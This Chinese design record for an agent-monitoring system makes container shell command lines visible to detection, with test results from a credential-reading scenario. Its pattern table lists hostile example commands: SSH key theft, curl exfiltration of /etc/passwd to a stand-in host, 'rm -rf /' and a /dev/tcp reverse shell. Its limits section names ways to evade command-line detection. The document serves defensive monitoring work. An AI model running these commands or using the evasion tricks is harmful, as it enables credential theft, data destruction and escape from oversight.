# ADR-0229：EXEC 事件现在产生带命令行的 action——绕过容器限制

- **状态**：Accepted（2026-11-23），已实现
- **相关**：ADR-0228（缺口定位）、0225（容器内不可观测）
- **决策类型**：分层修复（把已采集的事实送到检测层）

## 1. 问题

ADR-0228 定位：`full_command`（完整命令行）**已采集**，但只用于 agent 身份识别，
**没有任何检测规则读它**。

**两条路径都不通**：
- `execve` **syscall** 事件：args 只有用户态指针，取不到字符串；
- **`EXEC`** 事件（含 `full_command`）：路由到 `Signals`，**不产生 action**。

## 2. 修复

新增 `exec_action(event)`：从 `EXEC` 事件构造 `ProcessExec` action，
`normalized_args` 含 `NormalizedArg::Command(full_command)` 与 `Path(filename)`。

**在 `Some("EXEC")` 分支里调用**：

```rust
Some("EXEC") => {
    if let Some((child, parent, info, pgid)) = parse_exec_event(event) {
        if let Some(action) = exec_action(event) {
            buffer.push_action(action);          // ← 新增
        }
        signal_graph.observe_exec(child, parent, info, pgid, event.timestamp);
    }
}
```

**注意顺序**：`exec_action` 在 `observe_exec` **之前**调用，
因为后者会消耗 `info`。

## 3. 实测：容器内的命令现在可见

同一场景（`cred-simple`，Agent 执行 `cat /tmp/credfix/.netrc`）：

| 指标 | 修复前 | **修复后** |
|---|---|---|
| `ProcessExec` action 数 | 20–30 | **64** |
| 含 `credfix` 的 `ProcessExec` | **0** | **1** |

**那一条的内容**：

```json
[{"Command":"/bin/sh -c cat /tmp/credfix/.netrc "},{"Path":"/bin/sh"}]
```

**这是容器内 `run_shell` 的命令——ADR-0225 说"不可观测"的那个。**

## 4. 这绕过了容器限制

**关键洞察**：ADR-0225 的观察是"容器内 `cat` 的文件操作不可见"。

**但 `bash`/`sh` 的 EXEC 事件是可见的**（ADR-0228 §8.1 已发现）。

**所以不需要看 `cat` 的文件操作——看它的父 `sh -c ...` 的命令行就够了。**

| 层 | 可见性 |
|---|---|
| 容器内 `cat` 的文件操作 | ❌ |
| **容器内 `sh -c ...` 的 EXEC** | ✅ |
| **`sh -c ...` 的完整命令行** | ✅ **现在进入 action** |

**所以"通过 shell 执行的命令"是可检测的，不需要解决容器可见性。**

## 5. 可检测的模式

有了带命令行的 `ProcessExec` action，以下模式可判定（**未实现规则**）：

| 模式 | 命令例 |
|---|---|
| 凭据访问 | `sh -c 'cat ~/.ssh/id_rsa'` |
| 数据外泄 | `sh -c 'curl -d @/etc/passwd evil'` |
| 破坏性操作 | `sh -c 'rm -rf /'` |
| 反向 shell | `sh -c 'bash -i >& /dev/tcp/...'` |

**这些都是"命令行即可判定"的。**

## 6. 诚实边界

1. **未实现检测规则**——只让命令行进入 action 层。
2. **`ProcessExec` 数从 20–30 增到 64**——事件量增加，**未评估性能影响**。
3. **命令行可被规避**（`c""at`、base64、变量拼接）。
4. **`full_command` 有长度上限**，超长截断。
5. **只测了一个场景**。

## 7. 第 2 条需要关注

**`ProcessExec` 从 20–30 增到 64（约 2.5 倍）。**

**原因**：之前只有 `execve` syscall 事件产生 action，现在 `EXEC` 事件也产生——
**两条路径都产生，可能重复计数。**

**若重复，则同一个 exec 会被记两次。**

**已查证（§8.1）：无重复**——64 个 `(pid, args)` 组合全部唯一，`syscall_name` 全是
`execve`。**所以 20–30 → 64 是修复前漏了一半 exec，不是重复计数。**

## 8. 下一步

1. ~~查是否重复计数~~ **已查：无重复，反而补上了漏掉的一半**（§8.1）；
2. 实现检测规则（§5）；
3. 评估性能影响。

**第 1 条优先**——重复 action 会污染计数与归因。

## 8.1 已查：无重复计数——之前的 20–30 是漏了一半

**担心 `ProcessExec` 从 20–30 增到 64 是重复计数**（`execve` syscall 与 `EXEC` 事件
两条路径都产生 action）。实测：

| 检查 | 结果 |
|---|---|
| 重复的 `(pid, normalized_args)` 组合 | **0** |
| `syscall_name` 分布 | `execve`: **64**（全部） |

**所以 64 个都是唯一的 exec，没有重复。**

**这说明修复前只捕获了约一半的 exec**——`execve` syscall 路径能产生 action，
但许多 exec 只有 `EXEC` 事件（如容器内的 `sh -c`）。

**因此这次修复不只是"把命令行送进 action"，还补上了一半的 exec 可见性。**

## 9. 下一步

- 修复：§2。
- 命令行进入 action：§3。
- 绕过容器限制：§4。
